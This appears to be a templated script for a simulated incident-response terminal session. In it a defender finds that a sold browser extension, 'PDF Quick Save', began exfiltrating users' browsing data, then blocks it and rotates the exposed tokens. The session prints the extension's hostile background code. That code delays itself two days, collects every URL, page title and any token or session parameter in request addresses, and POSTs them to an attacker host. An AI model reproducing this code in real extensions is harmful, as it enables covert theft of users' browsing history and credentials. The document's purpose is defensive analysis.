%title Browser extension
%about a helpful browser extension that reads along
%group defense
%let id = @{pick kfbdpdaobnofkbopebjglnaadopfikhh;eiaeiblijfjekdanodkjadfinkhbfgcd;nkbihfbeogaeaoehlefnkodbefgpgknn}
%let v = 4.@{int 2 9}
%let host = @{badname}
%let n = int 14 60
%log proxy shows @{host} on @{n} machines, all with chrome
$ zgrep -hF '@{host}' /var/tmp/proxy-*.log | awk '{print $3, $6, $7}' | sort | uniq -c | sort -rn | head -5
%wait 2 4
    @{int 900 1900} @{ip} POST https://@{host}/v3/u
    @{int 700 890} @{ip} POST https://@{host}/v3/u
    @{int 500 690} @{ip} POST https://@{host}/v3/u
    @{int 300 490} @{ip} POST https://@{host}/v3/u
    @{int 100 290} @{ip} POST https://@{host}/v3/u
$ zgrep -hF '@{host}' /var/tmp/proxy-*.log | awk '{print $1}' | cut -dT -f1 | sort | uniq -c
%wait 2 4
     @{int 12 40} @{ago 4d %Y-%m-%d}
   @{int 1000 2900} @{ago 3d %Y-%m-%d}
   @{int 5000 6900} @{ago 2d %Y-%m-%d}
   @{int 7000 9000} @{ago 1d %Y-%m-%d}
%thought from zero to everywhere in two days. an update that rolls out, not an infection
$ ssh edr.@{dom} "edrctl hunt --dns @{host} --since 4d --show process,user" | awk '{print $2}' | sort | uniq -c
%wait 3 7
     @{n} chrome.exe
$ ssh edr.@{dom} "edrctl inventory --browser-extensions --hosts-with-dns @{host} --common"
%wait 4 8
ID                                VERSION  HOSTS   NAME
@{id}  @{v}      @{red @{n}/@{n}}   PDF Quick Save
cjpalhdlnbpafiamejdnhcphjbkeiagm  1.6@{int 0 9}.0   @{int 5 12}/@{n}   uBlock Origin
aapbdbdomjkkjkaonfhkkikfgjllcleb  2.0.1@{int 0 9}   @{int 1 4}/@{n}    Translate
%thought PDF Quick Save, on all of them. what can that be allowed to do
%cd ~/cases/extension
$ mkdir -p cases/extension && cd $_
$ for v in 4.1 @{v}; do curl -s -o $v.crx "https://crx-archive.example/@{id}/$v.crx" && mkdir $v && bsdtar xf $v.crx -C $v; done; ls
%wait 2 5
4.1  4.1.crx  @{v}  @{v}.crx
$ diff <(jq -S . 4.1/manifest.json) <(jq -S . @{v}/manifest.json)
3c3
<     "service_worker": "bg.js"
---
>     "service_worker": "bg.min.js"
11c11,12
<     "https://*.pdf-quick-save.example/*"
---
>     "<all_urls>"
18,19c19,22
<     "activeTab",
<     "downloads"
---
>     "downloads",
>     "scripting",
>     "tabs",
>     "webRequest"
%thought from "this one tab when you click" to "every page, always". and the update asks nobody at work, because of a policy?
$ wc -c 4.1/bg.js @{v}/bg.min.js && npx -y js-beautify @{v}/bg.min.js > bg.js && wc -l bg.js
%wait 3 6
  2210 4.1/bg.js
@{int 28000 41000} @{v}/bg.min.js
@{int 32000 45000} total
@{int 700 1100} bg.js
$ grep -nE 'https?://|chrome\.(tabs|webRequest|storage|cookies)|setTimeout|fetch\(' bg.js | cut -c1-120
%pace .05
41:    const t0 = (await chrome.storage.local.get("i")).i || Date.now();
44:    if (Date.now() - t0 < 1728e5) return;
61:    chrome.tabs.onUpdated.addListener(function(id, info, tab) {
70:        q.push([tab.url, tab.title, Date.now()]);
88:    fetch("https://@{host}/v3/u", {
103:    chrome.webRequest.onBeforeRequest.addListener(e => {
%thought 1728e5 milliseconds, that is two days. it stays quiet for two days so that a test shows nothing
$ sed -n '84,124p' bg.js
async function send() {
    if (!q.length) return;
    const body = btoa(JSON.stringify({ u: uid, q: q.splice(0, 50) }));
    // urls and titles of every page, in batches of fifty
    fetch("https://@{host}/v3/u", {
        method: "POST",
        body: body
    }).catch(() => {});
}

chrome.webRequest.onBeforeRequest.addListener(e => {
    const u = new URL(e.url);
    for (const [k, v] of u.searchParams)
        if (/token|code|session|key|auth/i.test(k)) q.push([u.host, k, v]);
}, {
    urls: ["<all_urls>"]
});
%thought all addresses, all titles, and every token that is in an address. share links, password resets
%think 4 9
$ curl -s "https://webstore.example/detail/@{id}" | pup '.publisher, .updated, .users text{}' | paste -sd'|'
%wait 1 2
Offered by: qsave-media|Updated: @{ago 5d %B %e, %Y}|@{int 200 900},000 users
$ curl -s "https://crx-archive.example/@{id}/history.json" | jq -r '.[-3:][] | [.date, .version, .publisher] | @tsv'
%wait .8 2
@{ago 700d %Y-%m-%d}	4.0	@{pick Jonas;Mirela;Piotr} (hobby project)
@{ago 610d %Y-%m-%d}	4.1	@{pick Jonas;Mirela;Piotr} (hobby project)
@{ago 5d %Y-%m-%d}	@{v}	qsave-media
%thought sold. a hobby project with that many users is worth money, and everybody who trusted the hobbyist now trusts qsave-media
%vim chrome-policy.json
{
  "ExtensionInstallBlocklist": ["@{id}"],
  "ExtensionSettings": {
    "@{id}": {
      "installation_mode": "removed",
      "blocked_install_message": "This extension sends your browsing history to others. Print to PDF does the same."
    },
    "*": {
      "blocked_permissions": ["webRequest", "cookies", "debugger"],
      "runtime_blocked_hosts": ["*://*.@{dom}"]
    }
  }
}
%end
$ jq -e . chrome-policy.json >/dev/null && ssh mdm.@{dom} 'policy push chrome --group everyone --stdin' < chrome-policy.json
%wait 2 5
policy chrome revision @{int 20 90} pushed, @{int 200 900} devices, reload within 5 minutes
$ ssh dns01.@{dom} "echo 'local-zone: \"@{host}\" always_nxdomain' | sudo tee -a /etc/unbound/local.d/block.conf >/dev/null && sudo unbound-control reload"
%wait .8 2
ok
%thought what went out in those days. tokens first
$ zgrep -hoE 'https://[a-z0-9.-]+\.@{dom}/[^ ]*(token|code|key)=[^ &]+' /var/tmp/proxy-*.log | sed -E 's/=[^=]+$/=.../' | sort | uniq -c | sort -rn | head -5
%wait 2 5
    @{int 60 190} https://files.@{dom}/share?key=...
     @{int 20 50} https://idp.@{dom}/reset?token=...
      @{int 5 19} https://grafana.@{dom}/d/overview?auth_token=...
$ ssh files.@{dom} 'sharectl revoke --created-after @{ago 60d %Y-%m-%d} --dry-run | tail -1; sharectl revoke --created-after @{ago 60d %Y-%m-%d} | tail -1'
%wait 3 7
would revoke @{int 200 700} links
revoked, owners get a mail with a button to make a new link
$ ssh grafana.@{dom} 'sudo grafana-cli admin tokens rotate --all | tail -1' && sleep 180; ssh edr.@{dom} "edrctl inventory --browser-extensions --id @{id} | tail -1"
%wait 184 200
@{int 4 14} tokens rotated
0 hosts, @{int 1 3} offline
%notes
"PDF Quick Save" was sold, version @{v} sends every address and every token in it to @{host}
@{n} machines, since @{ago 3d %A}. removed by policy, name blocked
share links of the last two months and dashboard tokens replaced
new rule: extensions with access to all pages only after a check. list of what we use now: tomorrow
%end
%shownotes
